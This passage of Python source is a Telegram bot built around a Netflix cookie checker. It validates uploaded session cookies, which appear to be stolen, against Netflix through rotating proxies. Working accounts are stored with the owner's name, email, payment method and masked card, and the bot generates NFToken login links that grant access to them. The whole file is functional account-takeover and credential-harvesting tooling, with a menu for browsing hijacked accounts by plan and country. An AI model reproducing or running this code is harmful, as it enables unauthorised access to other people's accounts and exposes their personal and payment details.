            move_cookie_with_reason(cookie_path, broken_folder, cookie_file, "file read error")
            record_result("error", cookie_file, result_reason="file read error")
            return
        if kind == "missing_cookies":
            move_cookie_with_reason(cookie_path, failed_folder, cookie_file, "no netflix cookies")
            record_result("failed", cookie_file, result_reason="no netflix cookies")
            return

        bundle = task.get("bundle") or {}
        netscape_content = bundle.get("netscape_text", "")
        bundle_file = task.get("bundle_file") or cookie_file
        bundle_label = task.get("bundle_label") or cookie_file
        remove_source = task.get("remove_source_during_result", True)

        plan_key = plan_name = result_type = result_reason = result_country = None
        result_on_hold = False
        info = None

        try:
            cookies = bundle.get("cookies") or cookies_dict_from_netscape(netscape_content)
            if not cookies or not has_required_netflix_cookies(cookies):
                if remove_source:
                    move_cookie_with_reason(cookie_path, failed_folder, cookie_file, "missing netflixid")
                else:
                    write_cookie_with_reason(failed_folder, bundle_file, "missing netflixid", netscape_content)
                result_type, result_reason = "failed", "missing netflixid"
                return

            session = requests.Session()
            apply_cookies(session, netscape_content)

            used = set()
            last_reason = "no response"
            for attempt in range(max_retry_attempts):
                proxy, proxy_index = get_next_proxy(used)
                if proxy_index is not None:
                    used.add(proxy_index)
                response_text, status_code, extracted_info, reason = get_account_page(
                    session, proxy, request_timeout=request_timeout_seconds,
                    fallback_account_page=fallback_account_page)
                last_reason = reason or last_reason
                if extracted_info and extracted_info.get("countryOfSignup") not in (None, "null"):
                    info = extracted_info
                    break
                if reason == "cookies expired":
                    break
                if status_code in retryable_status_codes and attempt < max_retry_attempts - 1:
                    continue
                break

            if info:
                is_subscribed = is_subscribed_account(info)
                result_country = info.get("countryOfSignup")
                result_type, plan_key, plan_name, result_on_hold = handle_result(
                    info, netscape_content, cookie_path, bundle_file, is_subscribed, cookies,
                    remove_source=remove_source)
            elif last_reason in ("timeout", "proxy error", "ssl error", "connection error") or \
                    (status_code in retryable_status_codes if status_code else False):
                result_type, result_reason = "error", last_reason
                if remove_source:
                    move_cookie_with_reason(cookie_path, broken_folder, cookie_file, last_reason)
                else:
                    write_cookie_with_reason(broken_folder, bundle_file, last_reason, netscape_content)
            else:
                result_type, result_reason = "failed", last_reason or "incomplete account page"
                if remove_source:
                    move_cookie_with_reason(cookie_path, failed_folder, cookie_file, result_reason)
                else:
                    write_cookie_with_reason(failed_folder, bundle_file, result_reason, netscape_content)
        except Exception:
            result_type, result_reason = "error", result_reason or "unexpected error"
            try:
                if remove_source:
                    move_cookie_with_reason(cookie_path, broken_folder, cookie_file, result_reason)
                else:
                    write_cookie_with_reason(broken_folder, bundle_file, result_reason, netscape_content)
            except Exception:
                pass
        finally:
            record_result(result_type or "error", bundle_label, plan_key, plan_name,
                          result_reason, result_country, result_on_hold, info)

    update_title()

    def worker():
        while not stop_requested.is_set():
            try:
                task = task_queue.get_nowait()
            except queue.Empty:
                break
            process_task(task)

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(num_threads)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    set_console_title("done")

# ----------------------------------------------------------------------
# CLI (unused by the bot)
# ----------------------------------------------------------------------
def main():
    create_base_folders()
    cleanup_stale_temp_files()
    config, _ = load_config()
    check_for_updates()
    path = input("cookie path: ").strip()
    if path and os.path.exists(path):
        check_cookies(path, 10, config)

# ======================================================================
# END CHECKER SOURCE
# ======================================================================


# ======================================================================
# BOT LAYER
# ======================================================================
load_dotenv()

BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
ALLOWED_USER_IDS = {int(x) for x in re.findall(r"-?\d+", os.getenv("ALLOWED_USER_IDS", ""))}
THREADS = max(1, min(200, int(os.getenv("THREADS", "8") or 8)))
MAX_UPLOAD_MB = int(os.getenv("MAX_UPLOAD_MB", "20") or 20)
MAX_UNZIP_MB = int(os.getenv("MAX_UNZIP_MB", "200") or 200)
MAX_ARCHIVE_FILES = int(os.getenv("MAX_ARCHIVE_FILES", "3000") or 3000)
MAX_QUEUE = int(os.getenv("MAX_QUEUE", "25") or 25)
JOB_TTL_HOURS = float(os.getenv("JOB_TTL_HOURS", "6") or 6)
DISPLAY_MODE = os.getenv("DISPLAY_MODE", "log").strip().lower()
NFT_MODE = os.getenv("NFTOKEN_MODE", "both").strip().lower()
PROXY_MODE = os.getenv("PROXY_MODE", "off").strip().lower()
JOBS_DIR = os.getenv("JOBS_DIR", "jobs").strip() or "jobs"
STORE_DIR = os.getenv("STORE_DIR", "store").strip() or "store"
HITS_PAGE_SIZE = max(3, min(20, int(os.getenv("HITS_PAGE_SIZE", "8") or 8)))
PORT = os.getenv("PORT") or "8080"
MAX_RESTARTS = int(os.getenv("MAX_RESTARTS", "50") or 50)

DB_PATH = os.path.join(STORE_DIR, "hits.db")
COOKIE_EXTS = (".txt", ".json")
PROXY_NAMES = {"proxy.txt", "proxies.txt", "proxy_list.txt"}

COMMANDS = [
    ("start", "Welcome message"),
    ("help", "How to use this bot"),
    ("hits", "Browse stored hits by plan or country"),
    ("ping", "Latency and runtime check"),
    ("selftest", "Check egress IP and Netflix reachability"),
    ("status", "Queue and job status"),
    ("cancel", "Drop your queued job"),
    ("id", "Show your Telegram user ID"),
]

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(name)s | %(message)s")
logging.getLogger("httpx").setLevel(logging.WARNING)
log = logging.getLogger("nfbot")

APP = None
LOOP = None
BASE_CONFIG = None
WORKER = None
WORKER_STARTED = False
STARTED_AT = time.time()
JOB_QUEUE = queue.Queue()
JOBS = {}
JOBS_LOCK = threading.Lock()
HOOK_LOCK = threading.Lock()


def _log_uncaught(exc_type, exc, tb):
    log.critical("UNCAUGHT", exc_info=(exc_type, exc, tb))


sys.excepthook = _log_uncaught
threading.excepthook = lambda a: log.critical(
    "THREAD CRASH %s", getattr(a.thread, "name", "?"), exc_info=(a.exc_type, a.exc_value, a.exc_traceback))


def esc(text) -> str:
    return str(text).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def authorized(update) -> bool:
    return not ALLOWED_USER_IDS or bool(update.effective_user and update.effective_user.id in ALLOWED_USER_IDS)


def _run(coro):
    return asyncio.run_coroutine_threadsafe(coro, LOOP)


def send_text(chat_id: int, text: str) -> None:
    try:
        _run(APP.bot.send_message(chat_id, text, parse_mode=ParseMode.HTML,
                                  link_preview_options=LinkPreviewOptions(is_disabled=True))).result(timeout=90)
    except Exception as exc:
        log.warning("send_text failed: %s", exc)


def send_document(chat_id: int, path: str, caption: str = "") -> bool:
    try:
        with open(path, "rb") as handle:
            _run(APP.bot.send_document(chat_id, document=handle, filename=os.path.basename(path),
                                       caption=caption[:1000], parse_mode=ParseMode.HTML)).result(timeout=300)
        return True
    except Exception as exc:
        log.warning("send_document failed: %s", exc)
        return False


# ----------------------------------------------------------------------
# Store
# ----------------------------------------------------------------------
EXTRA_COLUMNS = {
    "name": "TEXT", "member_since": "TEXT", "next_billing": "TEXT", "payment": "TEXT",
    "card": "TEXT", "quality": "TEXT", "streams": "TEXT", "price": "TEXT", "hold": "TEXT",
    "extra_member": "TEXT", "membership_status": "TEXT", "profiles": "TEXT",
    "profiles_count": "INTEGER", "nft_token": "TEXT", "nft_expires": "TEXT",
}


def db():
    conn = sqlite3.connect(DB_PATH, timeout=20)
    conn.row_factory = sqlite3.Row
    return conn


def db_one(sql, args=()):
    try:
        with db() as conn:
            return conn.execute(sql, args).fetchone()
    except Exception as exc:
        log.warning("db_one failed: %s", exc)
        return None


def db_all(sql, args=()):
    try:
        with db() as conn:
            return conn.execute(sql, args).fetchall()
    except Exception as exc:
        log.warning("db_all failed: %s", exc)
        return []


def init_store():
    os.makedirs(STORE_DIR, exist_ok=True)
    with db() as conn:
        conn.execute("""CREATE TABLE IF NOT EXISTS hits (
            id INTEGER PRIMARY KEY AUTOINCREMENT, job_id TEXT, user_id INTEGER, plan TEXT,
            country TEXT, email TEXT, path TEXT, size INTEGER, has_nft INTEGER DEFAULT 0, created REAL)""")
        existing = {r["name"] for r in conn.execute("PRAGMA table_info(hits)")}
        for column, ctype in EXTRA_COLUMNS.items():
            if column not in existing:
                conn.execute(f"ALTER TABLE hits ADD COLUMN {column} {ctype}")
        for index, col in (("idx_hits_plan", "plan"), ("idx_hits_country", "country"),
                           ("idx_hits_email", "email"), ("idx_hits_created", "created")):
            conn.execute(f"CREATE INDEX IF NOT EXISTS {index} ON hits({col})")


def slugify(value: str, fallback: str = "unknown") -> str:
    return (re.sub(r"[^\w.\- ]+", "_", str(value or "")).strip().replace(" ", "_")[:60]) or fallback


def known_emails() -> set:
    return {(r["email"] or "").lower() for r in db_all("SELECT email FROM hits")}


def make_result_hook(job_id: str, user_id: int, stats: dict, seen: set):
    def hook(info, file_path, nftoken, is_subscribed):
        email = (decode_netflix_value(info.get("email")) or "").strip()
        key = (email or "unknown").lower()
        with HOOK_LOCK:
            if key in seen:
                stats["duplicate"] += 1
                try:
                    os.remove(file_path)
                except OSError:
                    pass
                return False
            seen.add(key)

        country = decode_netflix_value(info.get("countryOfSignup")) or "Unknown"
        plan = derive_plan_info(info, is_subscribed)[1] or "Unknown"
        profiles = decode_netflix_value(info.get("profilesDisplay")) or ""
        count = info.get("profileCount")
        if count is None:
            count = len([p for p in profiles.split(",") if p.strip()]) if profiles else 0
        token = (nftoken or {}).get("token") if isinstance(nftoken, dict) else None
        expires = (nftoken or {}).get("expires_at_utc") if isinstance(nftoken, dict) else None

        country_dir = os.path.join(STORE_DIR, slugify(plan), slugify(country))
        os.makedirs(country_dir, exist_ok=True)
        dest = os.path.join(country_dir, f"{uuid.uuid4().hex[:10]}_{slugify(email or 'hit', 'hit')}.txt")
        try:
            shutil.copy2(file_path, dest)
        except Exception:
            dest = file_path

        try:
            with db() as conn:
                conn.execute(
                    "INSERT INTO hits (job_id,user_id,plan,country,email,path,size,has_nft,created,"
                    "name,member_since,next_billing,payment,card,quality,streams,price,hold,"
                    "extra_member,membership_status,profiles,profiles_count,nft_token,nft_expires)"
                    " VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                    (job_id, user_id, plan, country, email or "unknown", dest,
                     os.path.getsize(dest) if os.path.exists(dest) else 0, 1 if token else 0, time.time(),
                     decode_netflix_value(info.get("accountOwnerName")) or "UNKNOWN",
                     format_member_since(info.get("memberSince")),
                     format_display_date(info.get("nextBillingDate")),
                     decode_netflix_value(info.get("paymentMethodType")) or "N/A",
                     decode_netflix_value(info.get("maskedCard")) or "",
                     decode_netflix_value(info.get("videoQuality")) or "UNKNOWN",
                     (decode_netflix_value(info.get("maxStreams")) or "UNKNOWN").rstrip("}"),
                     decode_netflix_value(info.get("planPrice")) or "N/A",
                     decode_netflix_value(info.get("holdStatus")) or "UNKNOWN",
                     decode_netflix_value(info.get("showExtraMemberSection")) or "No",
                     decode_netflix_value(info.get("membershipStatus")) or "UNKNOWN",
                     profiles or "NONE", count, token or "", expires or ""))
            stats["hits"] += 1
        except Exception as exc:
            log.warning("store insert failed: %s", exc)
        return True

    return hook


# ----------------------------------------------------------------------
# Extraction helpers
# ----------------------------------------------------------------------
def safe_extract(zip_path: str, dest: str) -> int:
    dest_real = os.path.realpath(dest)
    written, budget = 0, MAX_UNZIP_MB * 1024 * 1024
    with zipfile.ZipFile(zip_path) as zf:
        members = [m for m in zf.infolist() if not m.is_dir()]
        if len(members) > MAX_ARCHIVE_FILES:
            raise ValueError(f"{len(members)} files, limit {MAX_ARCHIVE_FILES}")
        for member in members:
            name = member.filename.replace("\\", "/").lstrip("/")
            if not name or name.startswith("__MACOSX/"):
                continue
            target = os.path.realpath(os.path.join(dest, name))
            if not (target == dest_real or target.startswith(dest_real + os.sep)):
                continue
            budget -= member.file_size
            if budget < 0:
                raise ValueError(f"exceeds {MAX_UNZIP_MB} MB")
            os.makedirs(os.path.dirname(target), exist_ok=True)
            try:
                with zf.open(member) as src, open(target, "wb") as out:
                    shutil.copyfileobj(src, out)
                written += 1
            except Exception as exc:
                log.warning("skip %s: %s", member.filename, exc)
    return written


def collect_cookie_files(raw_dir: str, input_dir: str) -> int:
    found = 0
    for cur, _d, files in os.walk(raw_dir):
        for name in files:
            if not name.lower().endswith(COOKIE_EXTS):
                continue
            dst = os.path.join(input_dir, name)
            base, ext = os.path.splitext(name)
            n = 1
            while os.path.exists(dst):
                dst = os.path.join(input_dir, f"{base}_{n}{ext}")
                n += 1
            try:
                shutil.move(os.path.join(cur, name), dst)
                found += 1
            except Exception:
                pass
    return found


def hoist_proxies(root: str, job_dir: str) -> None:
    for cur, _d, files in os.walk(root):
        for name in files:
            if name.lower() in PROXY_NAMES:
                src, dst = os.path.join(cur, name), os.path.join(job_dir, "proxy.txt")
                try:
                    if not os.path.exists(dst):
                        shutil.move(src, dst)
                    else:
                        with open(src, "r", encoding="utf-8", errors="ignore") as a, \
                             open(dst, "a", encoding="utf-8") as b:
                            b.write("\n" + a.read())
                        os.remove(src)
                except Exception:
                    pass


def zip_dir(src: str, dest: str) -> None:
    with zipfile.ZipFile(dest, "w", zipfile.ZIP_DEFLATED) as zf:
        for cur, _d, files in os.walk(src):
            for name in files:
                path = os.path.join(cur, name)
                zf.write(path, os.path.relpath(path, os.path.dirname(src)))


def load_proxies_at(job_dir: str):
    path = os.path.join(job_dir, "proxy.txt")
    if not os.path.exists(path):
        return []
    out = []
    with open(path, "r", encoding="utf-8", errors="ignore") as fh:
        for line in fh:
            proxy = _parse_proxy_line(line)
            if proxy:
                out.append(proxy)
    return out


def direct_marker(job_dir: str) -> None:
    path = os.path.join(job_dir, "proxy.txt")
    if not os.path.exists(path):
        with open(path, "w", encoding="utf-8") as fh:
            fh.write("# direct mode - no proxy\n")


def build_config(chat_id: int, live: bool) -> dict:
    cfg = copy.deepcopy(BASE_CONFIG)
    cfg.setdefault("notifications", {}).setdefault("telegram", {})
    cfg["notifications"]["telegram"].update({
        "enabled": bool(live), "bot_token": BOT_TOKEN, "chat_id": str(chat_id),
        "mode": "full", "plans": "all",
    })
    cfg["nftoken"] = NFT_MODE if NFT_MODE in {"both", "pc", "mobile", "false"} else "both"
    cfg.setdefault("display", {})["mode"] = DISPLAY_MODE if DISPLAY_MODE in {"log", "simple"} else "log"
    cfg.setdefault("performance", {})["nftoken_for_free"] = False
    return cfg


# ----------------------------------------------------------------------
# Job runner
# ----------------------------------------------------------------------
def run_job(job: dict) -> None:
    global RESULT_HOOK

    job_id, chat_id, user_id = job["id"], job["chat_id"], job["user_id"]
    job_dir = os.path.abspath(os.path.join(JOBS_DIR, job_id))
    raw_dir = os.path.join(job_dir, "raw")
    input_dir = os.path.join(job_dir, "input")
    results_root = os.path.join(job_dir, "Results")
    per_file_root = os.path.join(results_root, "per_file")
    stats = {"hits": 0, "duplicate": 0}
    os.makedirs(input_dir, exist_ok=True)

    with JOBS_LOCK:
        if job.get("cancelled"):
            send_text(chat_id, "Job cancelled.")
            return
        job["state"] = "running"
        job["started"] = time.time()

    try:
        upload = job["path"]
        if job["ext"] == ".zip":
            send_text(chat_id, "Extracting archive…")
            os.makedirs(raw_dir, exist_ok=True)
            try:
                extracted = safe_extract(upload, raw_dir)
            except Exception as exc:
                send_text(chat_id, f"Could not open archive: <code>{esc(exc)}</code>")
                job["state"] = "failed"
                return
            hoist_proxies(raw_dir, job_dir)
            moved = collect_cookie_files(raw_dir, input_dir)
            log.info("job %s: %s entries, %s cookie files", job_id, extracted, moved)
            if moved == 0:
                send_text(chat_id, "Archive held no <code>.txt</code> or <code>.json</code> files.")
                job["state"] = "failed"
                return
            shutil.rmtree(raw_dir, ignore_errors=True)
        else:
            shutil.copy2(upload, os.path.join(input_dir, os.path.basename(upload)))

        files = sorted(f for f in os.listdir(input_dir) if f.lower().endswith(COOKIE_EXTS))
        if not files:
            send_text(chat_id, "No cookie files reached the working folder.")
            job["state"] = "failed"
            return

        bulk = len(files) > 1
        if PROXY_MODE == "off":
            direct_marker(job_dir)
        has_proxy = bool(load_proxies_at(job_dir))

        send_text(
            chat_id,
            f"<b>{len(files)}</b> file(s) • {THREADS} threads • "
            f"{'proxies' if has_proxy else 'direct, Singapore egress'}\n"
            + ("One zip at the end. " if bulk else "")
            + "Duplicates skipped.",
        )

        RESULT_HOOK = make_result_hook(job_id, user_id, stats, known_emails())
        os.makedirs(per_file_root, exist_ok=True)
        cwd = os.getcwd()
        os.chdir(job_dir)
        try:
            for index, name in enumerate(files, start=1):
                before = set(os.listdir(results_root)) if os.path.isdir(results_root) else set()
                try:
                    check_cookies(os.path.join(input_dir, name), THREADS, build_config(chat_id, live=not bulk))
                except Exception as exc:
                    log.exception("file %s crashed", name)
                    send_text(chat_id, f"[{index}] error: <code>{esc(exc)}</code>")
                after = set(os.listdir(results_root)) if os.path.isdir(results_root) else set()
                created = [d for d in after - before if d.startswith(("Cookies_Method_", "Active_Subscriptions_"))]
                if created:
                    slot = os.path.join(per_file_root, f"file_{index:03d}")
                    os.makedirs(slot, exist_ok=True)
                    for d in created:
                        try:
                            shutil.move(os.path.join(results_root, d), os.path.join(slot, d))
                        except Exception:
                            pass
                for reason, amount in REASON_COUNTER.items():
                    stats[reason] = stats.get(reason, 0) + amount
                REASON_COUNTER.clear()
                log.info("[%s/%s] %s done", index, len(files), name)
        finally:
            os.chdir(cwd)
            RESULT_HOOK = None

        hit_files = []
        for cur, _d, fs in os.walk(per_file_root):
            hit_files.extend(os.path.join(cur, f) for f in fs if f.lower().endswith(".txt"))

        failed_dir, broken_dir = os.path.join(job_dir, "failed"), os.path.join(job_dir, "broken")
        failed_n = len(os.listdir(failed_dir)) if os.path.isdir(failed_dir) else 0
        broken_n = len(os.listdir(broken_dir)) if os.path.isdir(broken_dir) else 0

        lines = [f"<b>Finished</b> — {len(files)} file(s)",
                 f"• hits: <b>{stats['hits']}</b>"]
        if stats["duplicate"]:
            lines.append(f"• duplicates skipped: <b>{stats['duplicate']}</b>")
        if failed_n:
            lines.append(f"• failed: <b>{failed_n}</b>")
        if broken_n:
            lines.append(f"• network errors: <b>{broken_n}</b>")

        reasons = [(k, v) for k, v in stats.items() if k not in {"hits", "duplicate"} and isinstance(v, int) and v]
        if reasons:
            reasons.sort(key=lambda kv: -kv[1])
            lines.append("")
            lines.append("<b>Why files failed</b>")
            for reason, amount in reasons[:5]:
                lines.append(f"• {esc(reason)}: {amount}")

        send_text(chat_id, "\n".join(lines))

        if hit_files:
            archive = os.path.join(job_dir, f"hits_{int(time.time())}.zip")
            zip_dir(per_file_root, archive)
            send_document(chat_id, archive, caption=f"{stats['hits']} hit(s)")
            if not bulk:
                for path in hit_files[:20]:
                    send_document(chat_id, path)

        job["state"] = "done"
    except Exception as exc:
        log.exception("job %s crashed", job_id)
        job["state"] = "failed"
        send_text(chat_id, f"Job crashed: <code>{esc(exc)}</code>")
    finally:
        RESULT_HOOK = None
        job["finished"] = time.time()
        with JOBS_LOCK:
            try:
                os.remove(job["path"])
            except OSError:
                pass


def worker_loop() -> None:
    while True:
        job = JOB_QUEUE.get()
        try:
            if job is None:
                return
            run_job(job)
        except Exception:
            log.exception("worker loop error")
        finally:
            JOB_QUEUE.task_done()


def janitor_loop() -> None:
    while True:
        time.sleep(600)
        cutoff = time.time() - JOB_TTL_HOURS * 3600
        try:
            for name in os.listdir(JOBS_DIR):
                path = os.path.join(JOBS_DIR, name)
                if os.path.isdir(path) and os.path.getmtime(path) < cutoff:
                    shutil.rmtree(path, ignore_errors=True)
        except Exception:
            pass


# ----------------------------------------------------------------------
# Handlers
# ----------------------------------------------------------------------
async def cmd_start(update, _ctx) -> None:
    if not authorized(update):
        await update.message.reply_text("Not authorised.")
        return
    await update.message.reply_text(
        "<b>Netflix Cookie Checker</b>\n\n"
        "Send <code>.txt</code>, <code>.json</code> or <code>.zip</code>. "
        "Files run one at a time, duplicates are skipped, bulk returns a zip.\n\n"
        "/hits opens the store with NFToken buttons. /ping and /selftest for diagnostics.",
        parse_mode=ParseMode.HTML,
    )


async def cmd_help(update, _ctx) -> None:
    if not authorized(update):
        return
    await update.message.reply_text(
        "<b>Usage</b>\n"
        "1. Send cookie files or a zip.\n"
        "2. Duplicates are skipped; bulk returns one zip.\n"
        "3. /hits to browse stored accounts by plan or country.\n\n"
        f"Egress: <b>{'direct' if PROXY_MODE == 'off' else 'proxy'}</b> • threads <b>{THREADS}</b>",
        parse_mode=ParseMode.HTML,
    )


async def cmd_ping(update, _ctx) -> None:
    if not authorized(update):
        return
    started = time.perf_counter()
    msg = await update.message.reply_text("…")
    tg_ms = (time.perf_counter() - started) * 1000

    def db_probe():
        t0 = time.perf_counter()
        db_one("SELECT 1")
        return (time.perf_counter() - t0) * 1000

    db_ms = await asyncio.to_thread(db_probe)
    total = db_one("SELECT COUNT(*) c FROM hits")
    with JOBS_LOCK:
        queued, running = JOB_QUEUE.qsize(), sum(1 for j in JOBS.values() if j["state"] == "running")

    await msg.edit_text(
        "<b>Pong</b>\n"
        f"telegram: <code>{tg_ms:.0f} ms</code>\n"
        f"sqlite: <code>{db_ms:.1f} ms</code>\n"
        f"uptime: <code>{timedelta(seconds=int(time.time() - STARTED_AT))}</code>\n"
        f"queue: {queued} waiting • {running} running\n"
        f"worker: {'alive' if WORKER and WORKER.is_alive() else 'dead'}\n"
        f"tz: <code>{os.environ.get('TZ', 'unset')}</code>\n"
        f"stored: {total['c'] if total else 0}",
        parse_mode=ParseMode.HTML,
    )


async def cmd_selftest(update, _ctx) -> None:
    if not authorized(update):
        return
    msg = await update.message.reply_text("Probing…")

    def probe():
        out = []
        try:
            ip = requests.get("https://api.ipify.org?format=json", timeout=12).json().get("ip")
        except Exception as exc:
            ip = f"error {exc}"
        out.append(f"ip: {ip}")
        try:
            geo = requests.get(f"https://ipinfo.io/{ip}/json", timeout=12).json()
            out.append(f"geo: {geo.get('country')} / {geo.get('city')}")
        except Exception as exc:
            out.append(f"geo: error {exc}")
        try:
            r = requests.get("https://www.netflix.com/account/membership", headers=ACCOUNT_HEADERS,
                             timeout=20, allow_redirects=True)
            out.append(f"membership: HTTP {r.status_code}, {len(r.text)} bytes, final {r.url}")
            out.append(f"login redirect: {'yes' if '/login' in (r.url or '') else 'no'}")
        except Exception as exc:
            out.append(f"membership: error {exc}")
        return out

    lines = await asyncio.to_thread(probe)
    await msg.edit_text("<b>Selftest</b>\n<code>" + "\n".join(esc(l) for l in lines) + "</code>",
                        parse_mode=ParseMode.HTML)


async def cmd_status(update, _ctx) -> None:
    if not authorized(update):
        return
    uid = update.effective_user.id
    with JOBS_LOCK:
        mine = [j for j in JOBS.values() if j["user_id"] == uid and j["state"] in {"queued", "running"}]
        queued, running = sum(1 for j in JOBS.values() if j["state"] == "queued"), \
                          sum(1 for j in JOBS.values() if j["state"] == "running")
    total = db_one("SELECT COUNT(*) c FROM hits")
    body = (f"queue {queued} • running {running}\nyours {len(mine)}\n"
            f"stored {total['c'] if total else 0}")
    await update.message.reply_text(body)


async def cmd_cancel(update, _ctx) -> None:
    if not authorized(update):
        return
    uid = update.effective_user.id
    dropped = 0
    with JOBS_LOCK:
        for job in JOBS.values():
            if job["user_id"] == uid and job["state"] == "queued":
                job["cancelled"], job["state"] = True, "cancelled"
                dropped += 1
    await update.message.reply_text(f"Dropped {dropped}." if dropped else "Nothing queued.")


async def cmd_id(update, _ctx) -> None:
    await update.message.reply_text(f"<code>{update.effective_user.id}</code>", parse_mode=ParseMode.HTML)


async def cmd_check(update, _ctx) -> None:
    if authorized(update):
        await update.message.reply_text("Send the file or zip.")


def hits_menu() -> InlineKeyboardMarkup:
    total = db_one("SELECT COUNT(*) c FROM hits")
    total = total["c"] if total else 0
    rows = []
    plans = db_all("SELECT plan, COUNT(*) c FROM hits GROUP BY plan ORDER BY c DESC LIMIT 10")
    if plans:
        rows.append([InlineKeyboardButton("── by plan ──", callback_data="h:noop")])
        rows += [[InlineKeyboardButton(f"{r['plan']} ({r['c']})", callback_data=f"h:l:p:0:{r['plan']}")] for r in plans]
    countries = db_all("SELECT country, COUNT(*) c FROM hits GROUP BY country ORDER BY c DESC LIMIT 10")
    if countries:
        rows.append([InlineKeyboardButton("── by country ──", callback_data="h:noop")])
        rows += [[InlineKeyboardButton(f"{country_code_to_flag(r['country']) or '🌐'} {r['country']} ({r['c']})",
                                       callback_data=f"h:l:c:0:{r['country']}")] for r in countries]
    rows.append([InlineKeyboardButton("🕒 Latest", callback_data="h:l:a:0:-")])
    if total:
        rows.append([InlineKeyboardButton("🗑 Clear store", callback_data="h:purge")])
    return InlineKeyboardMarkup(rows)


async def cmd_hits(update, _ctx) -> None:
    if not authorized(update):
        return
    total = db_one("SELECT COUNT(*) c FROM hits")
    total = total["c"] if total else 0
    if not total:
        await update.message.reply_text("Store is empty.")
        return
    nft = db_one("SELECT COUNT(*) c FROM hits WHERE has_nft = 1")
    await update.message.reply_text(
        f"<b>Stored:</b> {total} (nftoken {nft['c'] if nft else 0})\nPick a plan or country:",
        parse_mode=ParseMode.HTML, reply_markup=hits_menu())


def account_card(row) -> str:
    lines = [
        f"👤 Name: {row['name'] or 'UNKNOWN'}",
        f"📧 Email: <code>{esc(row['email'])}</code>",
        f"🌍 Country: {row['country']}",
        f"📦 Plan: {row['plan']}",
        f"📅 Member Since: {row['member_since'] or 'UNKNOWN'}",
        f"🗓️ Next Billing: {row['next_billing'] or 'UNKNOWN'}",
        f"💳 Payment: {row['payment'] or 'N/A'}",
        f"🎞️ Quality: {row['quality'] or 'UNKNOWN'}",
        f"📺 Streams: {row['streams'] or 'UNKNOWN'}",
        f"💰 Price: {row['price'] or 'N/A'}",
        f"⏸️ Hold Status: {row['hold'] or 'UNKNOWN'}",
        f"👥 Extra Member: {row['extra_member'] or 'No'}",
        f"🛡️ Membership Status: {row['membership_status'] or 'UNKNOWN'}",
        f"🎭 Profiles ({row['profiles_count'] or 0}): {row['profiles'] or 'NONE'}",
    ]
    token = row["nft_token"]
    if token:
        lines += [f"📱 Phone Login: https://netflix.com/unsupported?nftoken={token}",
                  f"🖥️ PC Login: https://netflix.com/login?nftoken={token}",
                  f"📺 TV Login: https://netflix.com/tv8?nftoken={token}",
                  f"⏳ Valid Till (UTC): {row['nft_expires'] or 'UNKNOWN'}"]
    else:
        lines += ["📱 Phone Login: no NFToken", "🖥️ PC Login: no NFToken",
                  "📺 TV Login: no NFToken", "⏳ Valid Till (UTC): N/A"]
    return "\n".join(lines)


def account_buttons(token: str):
    if not token:
        return None
    return InlineKeyboardMarkup([[
        InlineKeyboardButton("📱 Phone", url=f"https://netflix.com/unsupported?nftoken={token}"),
        InlineKeyboardButton("🖥️ PC", url=f"https://netflix.com/login?nftoken={token}"),
        InlineKeyboardButton("📺 TV", url=f"https://netflix.com/tv8?nftoken={token}"),
    ]])


async def cb_hits(update, ctx) -> None:
    query = update.callback_query
    if not query or not authorized(update):
        return
    await query.answer()
    data = query.data or ""

    if data == "h:noop":
        return
    if data == "h:menu":
        total = db_one("SELECT COUNT(*) c FROM hits")
        if not total or not total["c"]:
            await query.edit_message_text("Store is empty.")
            return
        await query.edit_message_text(f"<b>Stored:</b> {total['c']}\nPick one:",
                                      parse_mode=ParseMode.HTML, reply_markup=hits_menu())
        return
    if data == "h:purge":
        await query.edit_message_text("Delete everything?", reply_markup=InlineKeyboardMarkup([[
            InlineKeyboardButton("Yes", callback_data="h:purge:yes"),
            InlineKeyboardButton("Back", callback_data="h:menu")]]))
        return
    if data == "h:purge:yes":
        removed = 0
        for row in db_all("SELECT path FROM hits"):
            try:
                os.remove(row["path"])
                removed += 1
            except Exception:
                pass
        with db() as conn:
            conn.execute("DELETE FROM hits")
        await query.edit_message_text(f"Wiped ({removed} files).")
        return

    if data.startswith("h:l:"):
        _, _, kind, page_raw, value = data.split(":", 4)
        page = max(0, int(page_raw or 0))
        where, args, title = ("plan = ?", (value,), f"Plan: {value}") if kind == "p" else \
            ("country = ?", (value,), f"Country: {value}") if kind == "c" else ("1=1", (), "Latest")
        total = db_one(f"SELECT COUNT(*) c FROM hits WHERE {where}", args)
        total = total["c"] if total else 0
        if not total:
            await query.edit_message_text("Nothing here.", reply_markup=hits_menu())
            return
        pages = max(1, (total + HITS_PAGE_SIZE - 1) // HITS_PAGE_SIZE)
        page = min(page, pages - 1)
        rows = db_all(f"SELECT * FROM hits WHERE {where} ORDER BY created DESC LIMIT ? OFFSET ?",
                      args + (HITS_PAGE_SIZE, page * HITS_PAGE_SIZE))
        keyboard = [[InlineKeyboardButton(
            (f"{country_code_to_flag(r['country']) or '🌐'} {r['email']}" + (" 🔑" if r["has_nft"] else ""))[:58],
            callback_data=f"h:s:{r['id']}")] for r in rows]
        nav = []
        if page > 0:
            nav.append(InlineKeyboardButton("◀", callback_data=f"h:l:{kind}:{page - 1}:{value}"))
        nav.append(InlineKeyboardButton(f"{page + 1}/{pages}", callback_data="h:noop"))
        if page + 1 < pages:
            nav.append(InlineKeyboardButton("▶", callback_data=f"h:l:{kind}:{page + 1}:{value}"))
        keyboard.append(nav)
        keyboard.append([InlineKeyboardButton("« Menu", callback_data="h:menu")])
        await query.edit_message_text(f"<b>{esc(title)}</b> — {total}\nTap to open.",
                                      parse_mode=ParseMode.HTML, reply_markup=InlineKeyboardMarkup(keyboard))
        return

    if data.startswith("h:s:"):
        row = db_one("SELECT * FROM hits WHERE id = ?", (int(data.split(":", 2)[2]),))
        if not row:
            await query.answer("Gone", show_alert=True)
            return
        path = row["path"]
        if not os.path.exists(path):
            await query.answer("File missing", show_alert=True)
            return
        try:
            with open(path, "rb") as handle:
                await ctx.bot.send_document(query.message.chat_id, document=handle,
                                            filename=os.path.basename(path).split("_", 1)[-1],
                                            caption=f"<code>{esc(row['email'])}</code>", parse_mode=ParseMode.HTML)
        except Exception as exc:
            await query.message.reply_text(f"Send failed: <code>{esc(exc)}</code>", parse_mode=ParseMode.HTML)
